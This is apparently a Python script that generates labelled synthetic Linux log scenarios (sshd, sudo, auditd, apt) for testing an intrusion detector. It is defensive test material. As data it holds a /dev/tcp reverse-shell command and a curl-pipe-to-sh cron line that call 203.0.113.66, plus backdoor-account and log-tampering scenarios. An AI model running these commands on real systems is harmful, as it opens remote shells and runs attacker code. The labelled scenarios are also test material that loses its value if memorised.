"""Generate the synthetic scenario dataset (WP-14).

    cd backend && uv run python ../eval/generate.py            # write eval/scenarios/
    cd backend && uv run python ../eval/generate.py --check    # fail if files differ

Deterministic: the same code writes byte-identical files (fixed start time,
per-scenario seeded randomness). Lines follow the recorded formats in
`fixtures/linux/` (Debian 12/13, Ubuntu 22.04/24.04 via rsyslog RFC 5424).
Addresses are documentation ranges (RFC 5737), names are made up, and no
customer data is used.
"""

# ruff: noqa: S108, S311, S604  (attack strings as data; seeded RNG for reproducibility;
# `shell=` is a login shell field)
from __future__ import annotations

import argparse
import hashlib
import json
import random
import sys
from collections.abc import Callable
from datetime import UTC, date, datetime, timedelta
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "backend"))
from app.evalset.schema import SCHEMA_VERSION, Scenario

DATASET_VERSION = "1.2.0"  # 1.2.0: atk-030 no longer a known gap (R01 day count)
OUT = Path(__file__).resolve().parent / "scenarios"
START = datetime(2026, 11, 2, 10, 0, tzinfo=UTC)
LABELED_AT = date(2026, 11, 29)

S = timedelta(seconds=1)
M = timedelta(minutes=1)
H = timedelta(hours=1)
D = timedelta(days=1)

ATTACKER = "203.0.113.66"
ATTACKER2 = "203.0.113.140"
OFFICE = "198.51.100.20"  # office NAT
OFFICE_NET = "198.51.100.0/24"
JUMP = "192.0.2.10"  # admin jump host
MONITOR = "192.0.2.50"
CI = "192.0.2.80"
KEY_ALICE = "SHA256:N/gbxUKxHzh0VJ3FjS9LFriO3t+QfFQo15TPaSnzJ5w"
KEY_DEPLOY = "SHA256:q2F9xGv1yL0mJ4cZ8tR7wE3sA6dK5hN1pB0uV9oI2zQ"
KEY_EVIL = "SHA256:Zx8cV7bN6mQ5wE4rT3yU2iO1pA0sD9fG8hJ7kL6zX5c"

SAFE_ARG = set("abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789_./:=,+-@%")


class Builder:
    """Writes one scenario's lines. `t` is the current log time."""

    def __init__(self, sid: str, servers: tuple[str, ...] = ("web-1",)) -> None:
        self.sid = sid
        self.servers = servers
        self.rng = random.Random(sid)
        self.t = START
        self.events: list[dict[str, Any]] = []
        self.serial = 1000
        self.uids = {"root": 0, "alice": 1000, "bob": 1001, "deploy": 1002, "www-data": 33,
                     "mallory": 1003, "nagios": 1004, "bastion": 999, "carol": 1005,
                     "ops-jo": 1006, "backup": 1007}  # fmt: skip

    # --- time ---------------------------------------------------------------------------
    def at(self, offset: timedelta) -> Builder:
        self.t = START + offset
        return self

    def wait(self, delta: timedelta) -> Builder:
        self.t += delta
        return self

    def _pid(self) -> int:
        return self.rng.randint(1200, 65000)

    def _port(self) -> int:
        return self.rng.randint(32768, 60999)

    # --- raw ----------------------------------------------------------------------------
    def line(self, server: str, pri: int, app: str, msg: str, procid: int | None = None) -> None:
        ts = self.t.strftime("%Y-%m-%dT%H:%M:%S.%f+00:00")
        host = f"srv-{server}"
        if procid is None:
            text = f"<{pri}>1 {ts} {host} {app} - - - {msg}"
        else:
            text = f"<{pri}>1 {ts} {host} {app} {procid} - -  {msg}"
        offset = round((self.t - START).total_seconds(), 6)
        self.events.append({"server": server, "offset_s": offset, "line": text})
        self.t += timedelta(milliseconds=self.rng.randint(5, 400))

    def silence_check(self, server: str) -> None:
        offset = round((self.t - START).total_seconds(), 6)
        self.events.append({"server": server, "offset_s": offset, "action": "silence_check"})

    # --- sshd ---------------------------------------------------------------------------
    def ssh_fail(self, srv: str, ip: str, user: str, invalid: bool = False) -> None:
        pid = self._pid()
        if invalid:
            self.line(srv, 38, "sshd", f"Invalid user {user} from {ip} port {self._port()}", pid)
            self.line(srv, 38, "sshd",
                      f"Failed password for invalid user {user} from {ip} port {self._port()} ssh2",
                      pid)  # fmt: skip
        else:
            self.line(srv, 85, "sshd", "pam_unix(sshd:auth): authentication failure; logname= "
                      f"uid=0 euid=0 tty=ssh ruser= rhost={ip}  user={user}", pid)  # fmt: skip
            self.line(srv, 38, "sshd", f"Failed password for {user} from {ip} port {self._port()} ssh2", pid)  # noqa: E501

    def ssh_ok(self, srv: str, user: str, ip: str, key: str | None = None) -> None:
        pid = self._pid()
        if key:
            msg = f"Accepted publickey for {user} from {ip} port {self._port()} ssh2: ED25519 {key}"
        else:
            msg = f"Accepted password for {user} from {ip} port {self._port()} ssh2"
        self.line(srv, 38, "sshd", msg, pid)
        uid = self.uids.get(user, 1100)
        self.line(srv, 86, "sshd",
                  f"pam_unix(sshd:session): session opened for user {user}(uid={uid}) by (uid=0)",
                  pid)  # fmt: skip

    # --- sudo / su ----------------------------------------------------------------------
    def sudo(self, srv: str, user: str, cmd: str, run_as: str = "root") -> None:
        self.line(srv, 85, "sudo", f"   {user} : PWD=/home/{user} ; USER={run_as} ; COMMAND={cmd}")
        self.line(srv, 86, "sudo", f"pam_unix(sudo:session): session opened for user {run_as}"
                  f"(uid=0) by {user}(uid={self.uids.get(user, 1100)})")  # fmt: skip

    def sudo_fail(self, srv: str, user: str, n: int, cmd: str) -> None:
        s = "s" if n > 1 else ""
        self.line(srv, 81, "sudo", f"   {user} : {n} incorrect password attempt{s} ; TTY=pts/0 ; "
                  f"PWD=/home/{user} ; USER=root ; COMMAND={cmd}")  # fmt: skip

    def sudo_denied(self, srv: str, user: str, cmd: str) -> None:
        self.line(srv, 81, "sudo", f"   {user} : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; "
                  f"USER=root ; COMMAND={cmd}")  # fmt: skip

    def su(self, srv: str, user: str, to: str = "root", ok: bool = True) -> None:
        if ok:
            self.line(srv, 37, "su", f"(to {to}) {user} on pts/0", self._pid())
        else:
            self.line(srv, 37, "su", f"FAILED SU (to {to}) {user} on pts/0", self._pid())

    # --- accounts -----------------------------------------------------------------------
    def useradd(self, srv: str, name: str, uid: int, shell: str = "/bin/bash") -> None:
        pid = self._pid()
        self.uids[name] = uid
        self.line(srv, 86, "useradd", f"new group: name={name}, GID={uid}", pid)
        self.line(srv, 86, "useradd", f"new user: name={name}, UID={uid}, GID={uid}, "
                  f"home=/home/{name}, shell={shell}, from=/dev/pts/0", pid)  # fmt: skip

    def add_to_group(self, srv: str, user: str, group: str, by: str = "root") -> None:
        self.line(srv, 86, "gpasswd", f"user {user} added by {by} to group {group}", self._pid())

    def usermod_group(self, srv: str, user: str, group: str) -> None:
        pid = self._pid()
        self.line(srv, 86, "usermod", f"add '{user}' to group '{group}'", pid)
        self.line(srv, 86, "usermod", f"add '{user}' to shadow group '{group}'", pid)

    def usermod_uid(self, srv: str, user: str, old: int, new: int) -> None:
        self.line(srv, 86, "usermod", f"change user '{user}' UID from '{old}' to '{new}'", self._pid())  # noqa: E501

    def lock(self, srv: str, user: str, unlock: bool = False) -> None:
        verb = "unlock" if unlock else "lock"
        self.line(srv, 86, "usermod", f"{verb} user '{user}' password", self._pid())

    # --- cron / systemd / rsyslog -------------------------------------------------------
    def crontab(self, srv: str, by: str, owner: str, op: str = "REPLACE") -> None:
        self.line(srv, 78, "crontab", f"({by}) {op} ({owner})", self._pid())

    def cron_run(self, srv: str, user: str, cmd: str) -> None:
        self.line(srv, 78, "CRON", f"({user}) CMD ({cmd})", self._pid())

    def unit(self, srv: str, verb: str, unit: str, desc: str = "Service") -> None:
        self.line(srv, 30, "systemd", f"{verb} {unit} - {desc}.", 1)

    def rsyslog(self, srv: str, stop: bool) -> None:
        what = "exiting on signal 15." if stop else "start"
        self.line(srv, 46, "rsyslogd", '[origin software="rsyslogd" swVersion="8.2302.0" '
                  f'x-pid="{self._pid()}" x-info="https://www.rsyslog.com"] {what}')  # fmt: skip

    # --- packages -----------------------------------------------------------------------
    def apt(self, srv: str, op: str, pkgs: list[str], user: str | None = "alice",
            cmd: str | None = None) -> None:  # fmt: skip
        stamp = self.t.strftime("%Y-%m-%d  %H:%M:%S")
        verb = {"Install": "install", "Remove": "remove", "Purge": "remove",
                "Upgrade": "upgrade"}[op]  # fmt: skip
        self.line(srv, 182, "apt-history", f"Start-Date: {stamp}")
        self.line(srv, 182, "apt-history", f"Commandline: {cmd or f'apt-get {verb} -y ' + ' '.join(pkgs)}")  # noqa: E501
        if user:
            uid = self.uids.get(user, 1000)
            self.line(srv, 182, "apt-history", f"Requested-By: {user} ({uid})")
        specs = ", ".join(f"{p}:amd64 (1.{i}.0-1)" for i, p in enumerate(pkgs))
        if op == "Upgrade":
            specs = ", ".join(f"{p}:amd64 (1.{i}.0-1, 1.{i}.1-1)" for i, p in enumerate(pkgs))
        self.line(srv, 182, "apt-history", f"{op}: {specs}")
        for i, p in enumerate(pkgs):
            ts = self.t.strftime("%Y-%m-%d %H:%M:%S")
            if op == "Install":
                self.line(srv, 182, "dpkg", f"{ts} install {p}:amd64 <none> 1.{i}.0-1")
            elif op == "Upgrade":
                self.line(srv, 182, "dpkg", f"{ts} upgrade {p}:amd64 1.{i}.0-1 1.{i}.1-1")
            else:
                self.line(srv, 182, "dpkg", f"{ts} {verb} {p}:amd64 1.{i}.0-1 <none>")
        self.line(srv, 182, "apt-history", f"End-Date: {self.t.strftime('%Y-%m-%d  %H:%M:%S')}")

    # --- auditd (audisp syslog plugin) --------------------------------------------------
    def _audit(self, srv: str, records: list[str]) -> None:
        self.serial += 1
        stamp = f"{self.t.timestamp():.3f}:{self.serial}"
        for r in records:
            kind, rest = r.split(" ", 1)
            self.line(srv, 14, "audisp-syslog", f"type={kind} msg=audit({stamp}): {rest}", 901)

    def _ids(self, user: str, euid: int) -> str:
        auid = self.uids.get(user, 1100)
        return (f"auid={auid} uid={euid} gid={euid} euid={euid} suid={euid} fsuid={euid} "
                f"egid={euid} sgid={euid} fsgid={euid} tty=pts0 ses=7")  # fmt: skip

    def _names(self, user: str, euid: int) -> str:
        n = "root" if euid == 0 else user
        return f'AUID="{user}" UID="{n}" GID="{n}" EUID="{n}" SUID="{n}" FSUID="{n}" EGID="{n}" SGID="{n}" FSGID="{n}"'  # noqa: E501

    @staticmethod
    def _arg(i: int, a: str) -> str:
        return f'a{i}="{a}"' if a and set(a) <= SAFE_ARG else f"a{i}={a.encode().hex().upper()}"

    def exec_(self, srv: str, user: str, exe: str, argv: list[str], root: bool = False) -> None:
        euid = 0 if root else self.uids.get(user, 1100)
        key = "bastion_exec_root" if root else "bastion_exec"
        comm = exe.rsplit("/", 1)[-1][:15]
        args = " ".join(self._arg(i, a) for i, a in enumerate(argv))
        self._audit(srv, [
            f"SYSCALL arch=c000003e syscall=59 success=yes exit=0 a0=1 a1=2 a2=3 a3=0 items=2 "
            f"ppid={self._pid()} pid={self._pid()} {self._ids(user, euid)} comm=\"{comm}\" "
            f"exe=\"{exe}\" subj=unconfined key=\"{key}\" ARCH=x86_64 SYSCALL=execve "
            f"{self._names(user, euid)}",
            f"EXECVE argc={len(argv)} {args}",
            f"PATH item=0 name=\"{exe}\" inode=1310801 dev=08:01 mode=0100755 ouid=0 ogid=0 "
            "rdev=00:00 nametype=NORMAL cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0",
        ])  # fmt: skip

    def file_write(self, srv: str, user: str, exe: str, path: str, key: str,
                   syscall: int = 257, nametype: str = "CREATE") -> None:  # fmt: skip
        parent = path.rsplit("/", 1)[0] + "/"
        comm = exe.rsplit("/", 1)[-1][:15]
        self._audit(srv, [
            f"SYSCALL arch=c000003e syscall={syscall} success=yes exit=3 a0=ffffff9c a1=7ffd "
            f"a2=441 a3=1b6 items=2 ppid={self._pid()} pid={self._pid()} {self._ids(user, 0)} "
            f"comm=\"{comm}\" exe=\"{exe}\" subj=unconfined key=\"{key}\" ARCH=x86_64 "
            f"SYSCALL=openat {self._names(user, 0)}",
            f"PATH item=0 name=\"{parent}\" inode=393217 dev=08:01 mode=040755 ouid=0 ogid=0 "
            "rdev=00:00 nametype=PARENT cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0",
            f"PATH item=1 name=\"{path}\" inode=394010 dev=08:01 mode=0100644 ouid=0 ogid=0 "
            f"rdev=00:00 nametype={nametype} cap_fp=0 cap_fi=0 cap_fe=0 cap_fver=0 cap_frootid=0",
        ])  # fmt: skip

    # --- common backgrounds -------------------------------------------------------------
    def history_logins(self, srv: str, user: str, ip_base: str, days: int, key: str | None = None,
                       hour: int = 9) -> None:  # fmt: skip
        """One login per working day from the user's usual network, ending before START."""
        for d in range(days, 0, -1):
            self.at(-d * D + (hour - 10) * H + self.rng.randint(0, 50) * M)
            self.ssh_ok(srv, user, f"{ip_base}.{self.rng.randint(20, 40)}", key=key)

    def history_units(self, srv: str, days: int, units: tuple[str, ...] = ("nginx.service",
                      "postgresql.service")) -> None:  # fmt: skip
        for d in range(days, 0, -1):
            self.at(-d * D + 3 * H)
            for u in units:
                self.unit(srv, "Started", u, u.split(".")[0])

    def history_packages(self, srv: str, days: tuple[int, ...] = (21, 14, 7, 3),
                         hour: int = 6) -> None:  # fmt: skip
        for i, d in enumerate(days):
            self.at(-d * D + (hour - 10) * H + 5 * M)
            self.apt(srv, "Install", [f"lib-maint{i}"], user="alice")


Labels = dict[str, Any]


def attack(rules_by_incident: list[tuple[list[str], str, str]], notes: str = "") -> Labels:
    incidents = [{"rules": sorted(r), "severity": sev, "playbook": pb}
                 for r, sev, pb in rules_by_incident]  # fmt: skip
    top = max(incidents, key=lambda i: ["low", "medium", "high", "critical"].index(i["severity"]))
    return {
        "verdict": "malicious",
        "expected_rules": sorted({r for i in incidents for r in i["rules"]}),
        "incidents": incidents,
        "severity": top["severity"],
        "playbook": top["playbook"],
        "notes": notes,
    }


def benign(exercises: list[str], notes: str = "") -> Labels:
    return {"verdict": "benign", "exercises": sorted(exercises), "notes": notes}


SCENARIOS: list[Callable[[], dict[str, Any]]] = []


def scenario(sid: str, title: str, description: str, tags: list[str] | None = None,
             servers: tuple[str, ...] = ("web-1",),
             tenant_config: dict[str, Any] | None = None) -> Callable[..., Any]:  # fmt: skip
    def wrap(fn: Callable[[Builder], Labels]) -> Callable[[Builder], Labels]:
        def make() -> dict[str, Any]:
            b = Builder(sid, servers)
            labels = fn(b)
            events = sorted(b.events, key=lambda e: e["offset_s"])
            start = START + timedelta(seconds=min(0.0, events[0]["offset_s"]))
            for e in events:
                e["offset_s"] = round(e["offset_s"] - (start - START).total_seconds(), 6)
            return {
                "schema_version": SCHEMA_VERSION,
                "id": sid,
                "title": title,
                "description": description,
                "tags": sorted(tags or []),
                "source": "synthetic",
                "start": start.isoformat(),
                "servers": list(servers),
                "tenant_config": tenant_config or {},
                "events": events,
                "labels": {**labels, "labeled_by": "generator",
                           "labeled_at": LABELED_AT.isoformat()},
            }

        SCENARIOS.append(make)
        return fn

    return wrap


# =========================================================================================
# Attack scenarios
# =========================================================================================
@scenario("atk-001-ssh-password-spray", "SSH password spray from one address",
          "One address tries common account names once each against web-1.", ["ssh", "spray"])
def _(b: Builder) -> Labels:
    for u in ("admin", "oracle", "test", "ubuntu", "pi", "postgres"):
        b.ssh_fail("web-1", ATTACKER, u, invalid=True)
        b.wait(3 * S)
    return attack([(["R01"], "medium", "block_ip")])


@scenario("atk-002-ssh-root-brute-force", "SSH brute force against root",
          "30 password guesses for root from one address within five minutes.", ["ssh"])
def _(b: Builder) -> Labels:
    for _ in range(30):
        b.ssh_fail("web-1", ATTACKER, "root")
        b.wait(8 * S)
    return attack([(["R01"], "medium", "block_ip")])


@scenario("atk-003-ssh-multi-server-attack", "One address attacks three servers",
          "The same address guesses passwords on web-1, db-1 and app-1.", ["ssh"],
          servers=("web-1", "db-1", "app-1"))
def _(b: Builder) -> Labels:
    for srv in ("web-1", "db-1", "app-1"):
        for u in ("root", "admin"):
            b.ssh_fail(srv, ATTACKER, u, invalid=u == "admin")
            b.wait(5 * S)
    return attack([(["R01"], "high", "block_ip")])


@scenario("atk-004-spray-then-login", "Password spray ending in a successful login",
          "A spray from one address finds alice's password and logs in.", ["ssh", "takeover"])
def _(b: Builder) -> Labels:
    for u in ("admin", "test", "bob", "deploy", "alice", "alice"):
        b.ssh_fail("web-1", ATTACKER, u, invalid=u in ("admin", "test"))
        b.wait(4 * S)
    b.ssh_ok("web-1", "alice", ATTACKER)
    return attack([(["R01", "R02"], "high", "account_takeover")])


@scenario("atk-005-root-brute-force-then-root-login", "Root brute force then root login",
          "25 guesses for root, then a root password login from the same address.", ["ssh"])
def _(b: Builder) -> Labels:
    for _ in range(25):
        b.ssh_fail("web-1", ATTACKER, "root")
        b.wait(5 * S)
    b.ssh_ok("web-1", "root", ATTACKER)
    return attack([(["R01", "R02", "R03"], "critical", "account_takeover")])


@scenario("atk-006-root-login-unknown-address", "Direct root login over SSH",
          "root logs in with a password from an address that is not an admin network.", ["ssh"])
def _(b: Builder) -> Labels:
    b.ssh_ok("web-1", "root", ATTACKER2)
    return attack([(["R03"], "high", "account_takeover")])


@scenario("atk-007-locked-account-key-login", "Login to a locked account with an SSH key",
          "bob was locked when he left; a key login for bob succeeds a week later.", ["ssh"])
def _(b: Builder) -> Labels:
    b.at(-7 * D)
    b.lock("web-1", "bob")
    b.at(0 * M)
    b.ssh_ok("web-1", "bob", ATTACKER2, key=KEY_EVIL)
    return attack([(["R03"], "critical", "account_takeover")])


@scenario("atk-008-service-account-ssh-login", "SSH login as a service account",
          "www-data, which should never log in, opens an SSH session.", ["ssh"])
def _(b: Builder) -> Labels:
    b.ssh_ok("web-1", "www-data", ATTACKER2)
    return attack([(["R03"], "high", "account_takeover")])


@scenario("atk-009-login-from-new-network", "Login from a network the user never used",
          "carol logs in every day from the office; today from an unknown provider.", ["ssh"])
def _(b: Builder) -> Labels:
    b.history_logins("web-1", "carol", "198.51.100", 10)
    b.at(0 * M)
    b.ssh_ok("web-1", "carol", ATTACKER2)
    return attack([(["R04"], "low", "investigate")])


@scenario("atk-010-backdoor-user", "New local user created",
          "Someone creates a regular account 'sysadm2' on web-1.", ["accounts"])
def _(b: Builder) -> Labels:
    b.useradd("web-1", "sysadm2", 1010)
    return attack([(["R05"], "medium", "lock_user")])


@scenario("atk-011-second-uid0-account", "Second UID 0 account",
          "An account 'toor' is created with UID 0, a hidden root.", ["accounts"])
def _(b: Builder) -> Labels:
    b.useradd("web-1", "toor", 0)
    return attack([(["R05"], "critical", "lock_user")])


@scenario("atk-012-user-changed-to-uid0", "Existing account changed to UID 0",
          "usermod sets the UID of bob to 0.", ["accounts"])
def _(b: Builder) -> Labels:
    b.usermod_uid("web-1", "bob", 1001, 0)
    return attack([(["R05"], "critical", "lock_user")])


@scenario("atk-013-attacker-adds-sudoer", "Account added to the sudo group",
          "A new account is added to sudo, giving it root.", ["accounts", "privilege"])
def _(b: Builder) -> Labels:
    b.add_to_group("web-1", "mallory", "sudo", by="root")
    return attack([(["R06"], "high", "lock_user")])


@scenario("atk-014-sudoers-dropin", "sudoers drop-in written",
          "A file under /etc/sudoers.d is created with tee (auditd).", ["auditd", "privilege"])
def _(b: Builder) -> Labels:
    b.file_write("web-1", "alice", "/usr/bin/tee", "/etc/sudoers.d/99-backdoor", "bastion_sudoers")
    return attack([(["R06"], "high", "investigate")])


@scenario("atk-015-root-authorized-keys-written", "root's authorized_keys written",
          "auditd records a write to /root/.ssh/authorized_keys.", ["auditd", "ssh-keys"])
def _(b: Builder) -> Labels:
    b.file_write("web-1", "alice", "/usr/bin/tee", "/root/.ssh/authorized_keys",
                 "bastion_ssh_keys", nametype="NORMAL")  # fmt: skip
    return attack([(["R07"], "high", "remove_ssh_key")])


@scenario("atk-016-unknown-key-login", "Login with a key never seen for that user",
          "deploy logs in with the same key every day; today with a different key.", ["ssh-keys"])
def _(b: Builder) -> Labels:
    b.history_logins("web-1", "deploy", "192.0.2", 6, key=KEY_DEPLOY)
    b.at(0 * M)
    b.ssh_ok("web-1", "deploy", "192.0.2.25", key=KEY_EVIL)
    return attack([(["R07"], "medium", "remove_ssh_key")])


@scenario("atk-017-not-in-sudoers", "Service account tries sudo",
          "www-data, which has no sudo rights, tries sudo (typical after a web shell).",
          ["privilege", "webshell"])
def _(b: Builder) -> Labels:
    b.sudo_denied("web-1", "www-data", "/usr/bin/id")
    return attack([(["R08"], "high", "contain_execution")])


@scenario("atk-018-sudo-password-guessing", "Repeated sudo password failures",
          "bob's session fails sudo authentication three times in a row.", ["privilege"])
def _(b: Builder) -> Labels:
    b.sudo_fail("web-1", "bob", 3, "/usr/bin/su")
    return attack([(["R08"], "medium", "investigate")])


@scenario("atk-019-crontab-replaced-www-data", "Crontab installed for www-data",
          "A crontab appears for the web server account.", ["persistence"])
def _(b: Builder) -> Labels:
    b.crontab("web-1", "www-data", "www-data")
    return attack([(["R09"], "medium", "remove_persistence")])


@scenario("atk-020-systemd-unit-dropped", "Unit file written to /etc/systemd/system",
          "auditd records a new unit file written with cp.", ["auditd", "persistence"])
def _(b: Builder) -> Labels:
    b.file_write("web-1", "alice", "/usr/bin/cp", "/etc/systemd/system/dbus-org.update.service",
                 "bastion_persistence")  # fmt: skip
    return attack([(["R09"], "high", "remove_persistence")])


@scenario("atk-021-logging-stopped-by-command", "rsyslog stopped with systemctl",
          "An admin account stops rsyslog with sudo; rsyslog logs that it exits.",
          ["evasion"])
def _(b: Builder) -> Labels:
    b.sudo("web-1", "alice", "/usr/bin/systemctl stop rsyslog")
    b.rsyslog("web-1", stop=True)
    return attack([(["R10"], "high", "investigate")])


@scenario("atk-022-auth-log-truncated", "auth.log truncated",
          "auditd sees a logged-in user truncate /var/log/auth.log.", ["auditd", "evasion"])
def _(b: Builder) -> Labels:
    b.file_write("web-1", "alice", "/usr/bin/truncate", "/var/log/auth.log", "bastion_log_tamper",
                 syscall=76, nametype="NORMAL")  # fmt: skip
    return attack([(["R10"], "high", "investigate")])


@scenario("atk-023-attack-tools-installed", "Attack tools installed with apt",
          "nmap and hydra are installed on a web server.", ["packages"])
def _(b: Builder) -> Labels:
    b.apt("web-1", "Install", ["nmap", "hydra"], user="alice")
    return attack([(["R11"], "high", "investigate")])


@scenario("atk-024-auditd-removed", "auditd purged",
          "The audit daemon is purged, blinding exec monitoring.", ["packages", "evasion"])
def _(b: Builder) -> Labels:
    b.apt("web-1", "Purge", ["auditd"], user="alice", cmd="apt-get purge -y auditd")
    return attack([(["R11"], "high", "investigate")])


@scenario("atk-025-reverse-shell-via-sudo", "Reverse shell started through sudo",
          "sudo runs bash -c with a /dev/tcp reverse shell.", ["execution"])
def _(b: Builder) -> Labels:
    b.sudo("web-1", "alice", "/usr/bin/bash -c bash -i >& /dev/tcp/203.0.113.66/4444 0>&1")
    return attack([(["R12"], "critical", "contain_execution")])


@scenario("atk-026-cron-download-and-execute", "Cron job downloads and runs a script",
          "A cron job pipes a remote script into sh every minute.", ["execution", "persistence"])
def _(b: Builder) -> Labels:
    for _ in range(3):
        b.cron_run("web-1", "www-data", "curl -fsSL http://203.0.113.66/u.sh | sh")
        b.wait(60 * S)
    return attack([(["R12"], "high", "contain_execution")])


@scenario("atk-027-miner-from-dev-shm", "Binary run from /dev/shm",
          "auditd sees a program started from /dev/shm (a typical coin miner).",
          ["auditd", "execution"])
def _(b: Builder) -> Labels:
    for _ in range(2):
        b.exec_("web-1", "www-data", "/dev/shm/.x", ["/dev/shm/.x", "-o", "pool.example:3333"])
        b.wait(30 * S)
    return attack([(["R12"], "medium", "contain_execution")])


@scenario("atk-028-full-account-takeover", "Full account takeover chain",
          "Spray, login as alice, new sudoer, crontab and a reverse shell within an hour.",
          ["takeover", "chain"])
def _(b: Builder) -> Labels:
    for u in ("admin", "test", "oracle", "pi", "ubuntu", "alice", "alice"):
        b.ssh_fail("web-1", ATTACKER, u, invalid=u != "alice")
        b.wait(5 * S)
    b.ssh_ok("web-1", "alice", ATTACKER)
    b.wait(4 * M)
    b.sudo("web-1", "alice", "/usr/sbin/useradd -m mallory")
    b.useradd("web-1", "mallory", 1003)
    b.wait(1 * M)
    b.add_to_group("web-1", "mallory", "sudo", by="root")
    b.wait(6 * M)
    b.crontab("web-1", "alice", "alice")
    b.wait(3 * M)
    b.sudo("web-1", "alice", "/usr/bin/bash -c bash -i >& /dev/tcp/203.0.113.66/4443 0>&1")
    return attack([(["R01", "R02", "R05", "R06", "R09", "R12"], "critical", "account_takeover")])


@scenario("atk-029-silent-after-compromise", "Server goes silent after a root login",
          "After a root login the server stops sending logs (rsyslog killed with -9).",
          ["evasion", "silence"])
def _(b: Builder) -> Labels:
    b.ssh_ok("web-1", "root", ATTACKER2)
    b.wait(20 * M)
    b.silence_check("web-1")
    return attack([(["R03", "R10"], "critical", "account_takeover")],
                  "R10 from Bastion's own silence check; login + defense evasion escalates.")


@scenario("atk-030-slow-brute-force", "Slow brute force under the thresholds",
          "One guess every 15 minutes for five hours: never 10 per window (R01 day count).",
          ["ssh"])
def _(b: Builder) -> Labels:
    for _ in range(20):
        b.ssh_fail("web-1", ATTACKER, "root")
        b.wait(15 * M)
    return attack([(["R01"], "medium", "block_ip")],
                  "Known gap: fixed windows miss low-and-slow guessing (docs/rules/R01).")


# =========================================================================================
# Benign scenarios
# =========================================================================================
@scenario("ben-001-admin-mistypes-password", "Admin mistypes the password twice",
          "alice fails twice from the office, then logs in.", ["ssh"])
def _(b: Builder) -> Labels:
    b.history_logins("web-1", "alice", "198.51.100", 5)
    b.at(0 * M)
    b.ssh_fail("web-1", "alice", OFFICE)
    b.wait(6 * S)
    b.ssh_fail("web-1", "alice", OFFICE)
    b.wait(8 * S)
    b.ssh_ok("web-1", "alice", OFFICE)
    return benign(["R01", "R02", "R04"])


@scenario("ben-002-office-nat-typos", "Several office users mistype once",
          "Four people behind the office NAT each fail once and log in.", ["ssh"])
def _(b: Builder) -> Labels:
    for u in ("alice", "bob", "carol", "deploy"):
        b.history_logins("web-1", u, "198.51.100", 4)
    b.at(0 * M)
    for u in ("alice", "bob", "carol", "deploy"):
        b.ssh_fail("web-1", u, OFFICE)
        b.wait(20 * S)
        b.ssh_ok("web-1", u, OFFICE)
        b.wait(2 * M)
    return benign(["R01", "R02"])


@scenario("ben-003-monitoring-key-logins", "Monitoring logs in every five minutes",
          "nagios logs in with its key from the monitoring host all day.", ["ssh", "monitoring"])
def _(b: Builder) -> Labels:
    b.at(-1 * D)
    for _ in range(40):
        b.ssh_ok("web-1", "nagios", MONITOR, key=KEY_DEPLOY)
        b.wait(5 * M)
    b.at(0 * M)
    for _ in range(6):
        b.ssh_ok("web-1", "nagios", MONITOR, key=KEY_DEPLOY)
        b.wait(5 * M)
    return benign(["R01", "R04", "R07"])


@scenario("ben-004-daily-key-logins", "Developer logs in daily with the same key",
          "alice logs in with her key from the office every day.", ["ssh", "ssh-keys"])
def _(b: Builder) -> Labels:
    b.history_logins("web-1", "alice", "198.51.100", 10, key=KEY_ALICE)
    b.at(0 * M)
    b.ssh_ok("web-1", "alice", "198.51.100.33", key=KEY_ALICE)
    return benign(["R04", "R07"])


@scenario("ben-005-dynamic-address-same-provider", "New address in the usual network",
          "carol's home router gets a new address in the same /24.", ["ssh"])
def _(b: Builder) -> Labels:
    b.history_logins("web-1", "carol", "198.51.100", 8)
    b.at(0 * M)
    b.ssh_ok("web-1", "carol", "198.51.100.201")
    return benign(["R04"])


@scenario("ben-006-root-from-jump-host", "root login from the admin jump host",
          "Configuration runs log in as root from the jump host, allowed by tenant config.",
          ["ssh", "tuned"], tenant_config={"rules": {"R03": {"allow_root_from": ["192.0.2.0/28"]}}})
def _(b: Builder) -> Labels:
    for _ in range(3):
        b.ssh_ok("web-1", "root", JUMP, key=KEY_DEPLOY)
        b.wait(20 * M)
    return benign(["R03"])


@scenario("ben-007-bastion-executor-logins", "Bastion's own executor logs in",
          "The bastion account logs in with its key to run an approved action.", ["ssh"])
def _(b: Builder) -> Labels:
    b.history_logins("web-1", "bastion", "192.0.2", 4, key=KEY_DEPLOY)
    b.at(0 * M)
    b.ssh_ok("web-1", "bastion", "192.0.2.3", key=KEY_EVIL)
    return benign(["R03", "R07"])


@scenario("ben-008-planned-deploy-user", "Planned creation of a deploy account",
          "Configuration management creates 'svc-deploy', tuned out per tenant.",
          ["accounts", "tuned"], tenant_config={"rules": {"R05": {"ignore_users": ["svc-*"]}}})
def _(b: Builder) -> Labels:
    b.useradd("web-1", "svc-deploy", 1020)
    return benign(["R05"])


@scenario("ben-009-package-creates-system-user", "Package install creates a system user",
          "Installing PostgreSQL creates the postgres system account; tenant reports none.",
          ["accounts", "packages", "tuned"],
          tenant_config={"rules": {"R05": {"report_system_users": False}}})
def _(b: Builder) -> Labels:
    b.history_packages("web-1")
    b.at(-4 * H)  # 06:00, the usual maintenance hour
    b.apt("web-1", "Install", ["postgresql-16"], user="alice")
    b.useradd("web-1", "postgres", 114, shell="/bin/bash")
    return benign(["R05", "R11"])


@scenario("ben-010-package-system-user-default", "System user from a package (default config)",
          "Same as ben-009 without tuning: R05 reports it at low severity.",
          ["accounts", "packages", "known-fp"])
def _(b: Builder) -> Labels:
    b.history_packages("web-1")
    b.at(-4 * H)
    b.apt("web-1", "Install", ["postgresql-16"], user="alice")
    b.useradd("web-1", "postgres", 114, shell="/bin/bash")
    return benign(["R05"], "Known false positive at low severity; tune report_system_users.")


@scenario("ben-011-onboarding-new-admin", "A new admin is added to sudo during onboarding",
          "IT adds the new colleague 'ops-jo' to sudo; tenant ignores ops-* accounts.",
          ["accounts", "tuned"],
          tenant_config={"rules": {"R05": {"ignore_users": ["ops-*"]},
                                   "R06": {"ignore_users": ["ops-*"]}}})
def _(b: Builder) -> Labels:
    b.useradd("web-1", "ops-jo", 1006)
    b.usermod_group("web-1", "ops-jo", "sudo")
    return benign(["R06"])


@scenario("ben-012-user-added-to-docker", "User added to a non-admin group",
          "bob joins the docker and www-data groups.", ["accounts"])
def _(b: Builder) -> Labels:
    b.add_to_group("web-1", "bob", "docker")
